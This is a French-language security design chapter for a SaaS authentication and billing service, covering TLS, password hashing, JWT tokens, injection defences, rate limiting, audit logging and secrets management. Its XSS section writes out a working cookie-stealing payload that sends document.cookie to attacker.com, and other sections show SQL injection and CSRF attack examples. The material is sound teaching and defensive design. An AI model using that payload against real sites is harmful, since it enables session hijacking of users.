# 6. Sécurité - Menaces et Défenses

## Principes de sécurité fondamentaux

### Defense in Depth
- Plusieurs couches de sécurité
- Pas de dépendance sur une seule défense
- Exemple : rate limit + strong password + email verify

### Least Privilege
- Chaque service obtient exactement ce qu'il faut
- API : accès DB minimal
- User : accès seulement à sa propre data

### Assume Breach
- Code contre l'hypothèse qu'attaquant a accès au réseau
- Encryption in transit (TLS)
- Encryption at rest (pour données sensibles)

---

## Niveau 1 : Transport Security (TLS/SSL)

### Obligation: HTTPS partout

**Configuration TLS 1.3 (minimum)**
- Désactiver TLS 1.2 (obsolète)
- Cipher suites modernes uniquement
  - TLS_AES_256_GCM_SHA384
  - TLS_CHACHA20_POLY1305_SHA256
- Perfect forward secrecy (ECDHE)
- OCSP stapling

**Certificats**
- Wildcard : *.auth.example.com (ou SAN)
- Provider : Let's Encrypt (gratuit, auto-renew)
- Expiration : 90 jours, auto-renew à 30 jours
- Monitoring : alertes 14 jours avant expiration

**HSTS (HTTP Strict Transport Security)**
```
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```
- max-age : 1 an (31536000 secondes)
- Empêche downgrade HTTPS → HTTP
- Browser cache : refuse tous les requests HTTP

**Certificate Pinning (optionnel)**
- Pour clients mobiles critiques
- Pin certificat ou issuer public key
- Risque : locked out si certificat changé
- Ne pas recommandé pour MVP

### Valider certificat côté client
- Tous les appels internes (vers Stripe, emails) : valider SSL
- Pas de `verify_ssl=False` (jamais en prod)

---

## Niveau 2 : Authentication & Authorization

### Authentication = "Qui es-tu?"

#### Passwords

**Requirement minimum**
- Longueur : >= 12 caractères (non <= 8)
- Complexité : 1 majuscule + 1 minuscule + 1 chiffre + 1 spécial
- Pas de dictionnairewords (zxcvbn library)
- Pas d'info perso (email, nom)
- Unicité : pas d'anciens passwords

**Hashing**
- Algorithm : PBKDF2-SHA256 minimum
- Iterations : >= 100,000 (OWASP 2023)
- Salt : cryptographiquement aléatoire, unique par user
- Temps de hash : 100-200ms acceptable
- Jamais : MD5, SHA1, SHA256(plaintext)

**Password storage**
```
hash = PBKDF2-SHA256(password, salt=urandom(32), iterations=100000)
store: {user_id, hash, salt, iterations}
```

**Validations côté client**
- Real-time feedback
- Zxcvbn library (JavaScript)
- Metre d'avertissement (faible/moyen/fort)
- Pas de transmission du plaintext sans TLS (toujours TLS)

**Password reset**
- Token : JWT signé, 1 heure expiry
- Token non réutilisable (invalidé après usage)
- Notification : email "reset initiated" toujours envoyé
- Ancien password requis (optionnel, ajoute sécurité)

#### Email Verification

**Pourquoi**
- Prouver propriété de l'email
- Empêcher spam signups
- Élément d'authentification (compte recovery)

**Token**
- JWT signé avec SECRET_KEY
- Contient : user_id, email, nonce
- Expiry : 24 heures
- One-time use : jeté après verification

**Vérification**
1. User reçoit email avec lien
2. Clique lien → token envoyé au serveur
3. Serveur valide JWT signature
4. Vérifier user existe
5. Marquer is_email_verified = TRUE
6. Invalider token (blacklist)

**Sécurité**
- Token jamais en plaintext (URL)
- Timeout court (24h, pas mois)
- Throttle attempts : 5 per hour per IP

#### Multi-Factor Authentication (MFA - optionnel post-MVP)

**Future : TOTP (Time-based One-Time Password)**
- Google Authenticator, Authy, Microsoft Authenticator
- Implementation : PyOTP library
- Backup codes : 10 codes alphanumériques
- Pas de SMS (trop faible vs phishing SIM swapping)

### Authorization = "T'as le droit?"

#### JWT Tokens (Access + Refresh)

**Access Token**
- Durée : 15 minutes
- Claims (payload) :
  - `sub` : user_id
  - `org_id` : organization_id
  - `email` : email address
  - `products` : ["SAAS1", "SAAS2"] liste produits actifs
  - `scopes` : ["saas1:read", "saas1:write"] permissions
  - `iat` : issued at timestamp
  - `exp` : expiration timestamp
- Signé : RS256 (asymétrique)
  - Private key : serveur auth (signature)
  - Public key : APIs clients (validation)
  - Jamais partager private key
- Stockage : localStorage ou sessionStorage (client)
- Envoi : `Authorization: Bearer <token>` header

**Refresh Token**
- Durée : 30 jours
- Claims :
  - `sub` : user_id
  - `jti` : JWT ID (unique token identifier)
  - `iat`, `exp`
- Stocké : en DB (hash SHA256)
- Utilisé pour : obtenir nouveau access_token
- Rotation : optionnel mais recommandé
  - Générer nouveau refresh_token à chaque refresh
  - Invalider ancien token
  - Prévient replay attacks

**Token Validation (introspection)**
- Signature RS256 : vérifie authentecité
- Expiration : vérifie pas expiré
- Issuer : vérifie correct auth server
- Blacklist : vérifie pas révoqué

**Revocation**
- Logout : marquer refresh_token comme revoked
- Password change : tous les tokens révoqués
- Suspicious activity : auto-revoke tous les tokens

**Sécurité des JWTs**
- Jamais de data sensible en payload (pas de passwords)
- Payload base64 (NOT encrypted) : observable
- Claims doivent être publics (user pourrait voir)
- Integrity garantie par signature (modification détectée)

#### Scope-based Permissions

**Scopes attribués au login**
```
Basé sur Plans actifs :

Plan BASIC :
  - {product}:read  (lire seulement)

Plan PRO :
  - {product}:read
  - {product}:write (créer/modifier)

Plan ENTERPRISE :
  - {product}:read
  - {product}:write
  - {product}:admin  (delete, config)
```

**Validation par API clients**
```
# Sur API 1, endpoint protégé
@permission_required('saas1:write')
def create_record(request):
    scopes = request.token_scopes  # from JWT
    if 'saas1:write' not in scopes:
        return 403 Forbidden
    ...
```

**Introspection endpoint**
- POST /oauth2/token/introspect/
- Prend token en input
- Retourne {active, scopes, exp, user_id}
- Utilisé par APIs pour valider

---

## Niveau 3 : Data Protection

### Encryption at Rest

**Database passwords**
- Hashing : PBKDF2-SHA256 (pas "encryption" reversible)
- Raison : même auth server ne devrait pas connaître plaintext password

**Sensitive fields** (optional pour MVP)
- Email : peut rester plaintext (searchable)
- Stripe customer ID : plaintext (tokens)
- Mais : stripe_subscription_id ne doit pas être exposé en API

**Database level**
- PostgreSQL encryption : pgcrypto (optionnel)
- TDE (Transparent Data Encryption) : EBS volumes encrypted
- S3 backups : S3-SSE (server-side encryption)

### Encryption in Transit

- TLS 1.3 pour tous les connections externes
- Stripe API calls : HTTPS + certificate validation
- Email service API : HTTPS + certificate validation
- Database connections : SSL mode "require" (ou "verify-ca" plus strict)

### Token Storage (Client-side)

**localStorage vs sessionStorage**
- localStorage : persiste, vulnérable à XSS (JavaScript peut accéder)
- sessionStorage : cleared au fermeture browser, toujours vulnérable à XSS

**Défense : HttpOnly cookies**
- Stocker token dans HttpOnly cookie
- JavaScript ne peut pas accéder (XSS-safe)
- Sent automatiquement à chaque request
- Cons : plus difficile avec CORS

**Approche recommandée pour MVP**
- Access token : localStorage (court-lived, 15 min)
- Refresh token : HttpOnly cookie (long-lived, 30 jours)
- Fallback : si pas de cookies, headers

---

## Niveau 4 : Input Validation & Output Encoding

### Input Validation = Whitelist, pas Blacklist

**Règles générales**
1. Valider type (string, number, date)
2. Valider longueur (min, max)
3. Valider format (regex, RFC standards)
4. Valider valeurs énumérées (enum, pas free text)
5. Rejeter invalide (400 Bad Request, pas 500)

**Exemples**

Email :
```
Format : RFC 5322 compatible
Length : <= 254 chars
Contains : @ et domain valide
Validations : DNS A/MX record (optionnel)
```

Password (registration) :
```
Length : 12-128 chars
Complexity : maj + min + digit + special
No dictionary words : zxcvbn score >= 3
Not common : pas dans top 100k breached passwords
```

Plan ID :
```
Type : UUID
Must exist : rechercher en DB
Must be active : is_active = TRUE
```

Subscription status :
```
Enum : ['pending', 'active', 'past_due', 'cancelled', 'expired']
Rien d'autre accepté
```

### Output Encoding = Escape pour contexte

**JSON responses**
- Toujours encoder HTML entities pour strings
- `<` → `\u003c`, `>` → `\u003e`, `&` → `\u0026`
- Django DRF fait ça automatiquement

**Emails (HTML)**
- Template auto-escape
- Paramètres user : escaper avant render
- Links : validate origin avant inclusion

**Logs**
- Jamais logger passwords ou tokens
- Encoder special chars (newlines → \n)
- Prévient log injection

---

## Niveau 5 : Injection Attacks Prevention

### SQL Injection

**Root cause** : construire queries avec string concatenation

**Prevention**
```
❌ WRONG :
query = f"SELECT * FROM users WHERE email = '{email}'"
                                          ↑ attacker controls

✅ CORRECT :
query = "SELECT * FROM users WHERE email = %s"
cursor.execute(query, [email])  # parameterized query
```

**Django ORM fait ça automatiquement**
```python
# Safe (Django ORM) :
User.objects.filter(email=email)

# Safe (parameterized) :
User.objects.raw('SELECT * FROM users WHERE email = %s', [email])

# Unsafe (never do) :
User.objects.raw(f'SELECT * FROM users WHERE email = {email}')
```

### XSS (Cross-Site Scripting)

**Root cause** : injecter JavaScript dans page

**Exemple**
```
# Si API retourne et client render sans encoding :
User provides : <img src=x onerror="fetch('http://attacker.com?cookie='+document.cookie)">

Client render : 
  <p><img src=x onerror="fetch('http://attacker.com?...')"></p>
  ↑ JavaScript executes, steals token
```

**Prevention**
1. Output encoding (vir haut) : `<` → `\u003c`
2. Content Security Policy (CSP) header
3. HttpOnly tokens (JavaScript ne peut pas accéder)
4. Avoid `dangerouslySetInnerHTML` (React)

**CSP Header**
```
Content-Security-Policy: 
  default-src 'self';
  script-src 'self';
  style-src 'self' 'unsafe-inline';
  img-src 'self' https:;
  connect-src 'self' https://api.stripe.com;
```

### CSRF (Cross-Site Request Forgery)

**Root cause** : browser auto-sends cookies, attacker makes you do actions

**Example**
```
# Attacker's site :
<img src="https://auth.example.com/logout/">

# Your browser sends :
GET /logout/ HTTP/1.1
Host: auth.example.com
Cookie: session=abc123  ← auto-sent
↑ you get logged out
```

**Prevention**
1. SameSite cookies : `Set-Cookie: token=...; SameSite=Strict`
2. CSRF tokens : form POST requires matching token
3. Custom headers : API requires `X-Requested-With` header
4. Referrer validation : vérifier origin

**Implementation**
```
Cookie: Set-Cookie: refresh_token=...; SameSite=Strict; HttpOnly
        Attacker's site ne peut pas envoyer ce cookie

Form: POST /auth/login/
      Body: {email, password, csrf_token: "random-string"}
      Attacker ne connaît pas le token (random)
```

---

## Niveau 6 : Rate Limiting & DOS Protection

### Rate Limiting (Throttling)

**Objectif** : limiter requêtes pour éviter abuse

**Stratégies**

Par IP (unauthenticated) :
```
POST /auth/register/  : 10 req/min par IP
POST /auth/login/     : 10 req/min par IP
POST /auth/refresh/   : 30 req/min par IP
```

Par Token (authenticated) :
```
GET  /v1/billing/plans/       : 1000 req/min par user
POST /v1/billing/subscribe/   : 100 req/min par org
```

Par User (sensitive) :
```
POST /auth/password-reset/    : 3 req/hour par email
POST /auth/verify-email/      : 5 req/hour par user
```

**Implementation**
- Redis counter : `ratelimit:{identifier}:{window}`
- INCR command : atomic increment
- EXPIRE : auto-clear après window
- Response header : `X-RateLimit-Remaining`, `X-RateLimit-Reset`
- Response 429 : "Too Many Requests"

### DDOS Protection

**Network level (CDN)**
- Cloudflare, AWS Shield, Akamai
- Bot detection
- Geographic filtering
- Anycast routing

**Application level**
- Rate limiting (vir haut)
- Connection limits (max concurrent)
- Request timeouts
- Graceful degradation (return 503)

### Brute Force Prevention

**Registation attack** (attacker crée 1M comptes)
```
Mitigation :
- Email verification required (attacker needs email access)
- CAPTCHA sur registration (human check)
- Rate limit 10 req/min par IP
```

**Login attack** (attacker essaie 1M passwords)
```
Mitigation :
- Strong password requirements (short list of options)
- Rate limit 10 req/min par IP
- Account lockout 15 min après 5 failed attempts
- Log all attempts (audit trail)
- Alert on unusual activity
```

**Password reset attack** (attacker reset user password)
```
Mitigation :
- Email verification (attacker needs email)
- Token expires 1h (narrow window)
- Link contains nonce (can't guess)
- Rate limit 3 resets/hour per email
- Notify user "password reset attempted"
```

---

## Niveau 7 : Audit & Compliance

### Audit Logging

**Quoi logger**
- Signups : email, timestamp, IP, user_agent
- Logins : success/failure, email, IP, timestamp
- Failed logins : all 5 failed attempts
- Password changes : timestamp, IP
- Token refreshes : (optional, high volume)
- Subscription changes : action, org, product, timestamp
- Webhook delivery : stripe event, status, response

**Comment logger**
```python
AuditLog.objects.create(
    user_id=user.id,
    action="login_success",
    ip_address=request.META.get('REMOTE_ADDR'),
    user_agent=request.META.get('HTTP_USER_AGENT'),
    status="success",
    data={
        'email': user.email,
        'session_id': session_id
    },
    created_at=now()
)
```

**Immuabilité**
- Aucune suppression de logs (append-only)
- Logs archivés après 90 jours (S3)
- Tamper detection : hash de log précédent

**Accès aux logs**
- Jamais exposé en API publique
- Dashboard admin seulement
- Encrypted at rest

### Compliance

**GDPR (EU)**
- Data subject rights : access, delete, portability
- Data minimization : stocker que nécessaire
- Purpose limitation : utiliser que pour stated purpose
- Consent : explicite, logged

**Mandatory**
- Privacy policy (legal review)
- Terms of service
- Data processing agreement (DPA) avec client
- Incident notification (72h)

**Données à supprimer sur demande**
```
User deletion :
  ✓ Delete User
  ✓ Delete Organization + Subscriptions
  ✓ Delete Invoices (peut aussi les archiver)
  ✓ Anonymize AuditLog (user_id → null)
  
  NOT :
  ✗ Ne pas supprimer Stripe data (Stripe décide)
```

---

## Niveau 8 : Secrets Management

### Où stocker secrets

**Jamais**
```
❌ Hardcoded dans code
❌ Committed dans Git
❌ Plaintext en config files
❌ Logged
❌ Shared par email
```

**Recommandé**
```
✓ Environment variables (.env file, not committed)
✓ Secrets manager (AWS Secrets Manager, HashiCorp Vault)
✓ Docker secrets (docker compose)
✓ Encrypted config (sops, git-crypt)
```

**Secrets critiques**
- `SECRET_KEY` (Django) : 50+ chars, aléatoire
- `JWT_PRIVATE_KEY` : RSA 2048+, stocker sécurisé
- `JWT_PUBLIC_KEY` : partagé, peut être public
- `STRIPE_SECRET_KEY` : jamais logger
- `STRIPE_WEBHOOK_SECRET` : jamais logger
- `SMTP_PASSWORD` : jamais logger
- `DATABASE_URL` : partagé seulement si besoin

**Rotation secrets**
- `SECRET_KEY` : 90 jours (break existing sessions)
- `STRIPE_WEBHOOK_SECRET` : au changement Stripe
- Database password : 90 jours
- SSH keys : 6 mois

### Key management

**JWT key pair**
```
Private key (server auth) : rotate tous les 2 ans
Public key (client APIs) : versionning
  - Ancien key : accepter 30 jours après rotation
  - Nouveau key : utiliser pour nouvelles signatures
  - Transition : APIs acceptent oldKey et newKey
```

**Database password**
```
Rotation procedure :
1. Create new password in DB
2. Update app config
3. Test
4. Deploy gradually (rolling)
5. Delete old password
```

---

## Niveau 9 : Dependency Security

### Vulnerability Scanning

**Tools**
- npm audit (JavaScript)
- pip audit (Python)
- Snyk (multi-language)
- OWASP Dependency-Check

**Schedule**
- Pre-commit : check direct dependencies
- Daily : scan installed packages
- PRs : block if high-severity CVE

**Response**
```
CVE found :
1. Assess severity (CVSS score)
2. Check patch available
3. Test patch in staging
4. Deploy to production
5. If no patch : isolate / mitigate
```

### Version Pinning

```
requirements.txt (Python) :
  Django==4.2.5          ← exact version (for production)
  djangorestframework==3.14.0

dev-requirements.txt :
  pytest~=7.4            ← compatible (7.4.x)
```

**Security updates**
- Monitor security advisories
- Auto-update patch versions (4.2.x)
- Test minor updates (4.x), approve manually
- Block major updates (5.x) unless critical

---

## Checklist Sécurité Pre-Launch

- [ ] TLS 1.3 only, valid certificate
- [ ] HSTS enabled, correct max-age
- [ ] Passwords hashed PBKDF2, 100k iterations
- [ ] Email verification required for login
- [ ] JWT RS256 asymmetric signing
- [ ] Token expiry : access 15m, refresh 30d
- [ ] Rate limiting : auth 10/min, API 1000/min
- [ ] CSRF protection : SameSite=Strict
- [ ] XSS protection : output encoding, CSP header
- [ ] SQL injection : parameterized queries only
- [ ] Audit logging : all sensitive actions
- [ ] Secrets : environment variables, not hardcoded
- [ ] HTTPS only : no HTTP fallback
- [ ] Dependency vulnerabilities scanned
- [ ] Error messages : don't reveal internals
- [ ] Health check : no auth required
- [ ] CORS : whitelist specific origins
- [ ] Stripe webhook signature : validated
- [ ] Database backups : encrypted, tested
- [ ] Load testing : verified capacity planning
- [ ] Incident response plan : documented
- [ ] Security team : contact info documented
- [ ] Privacy policy : reviewed by legal
- [ ] Data retention : policies documented

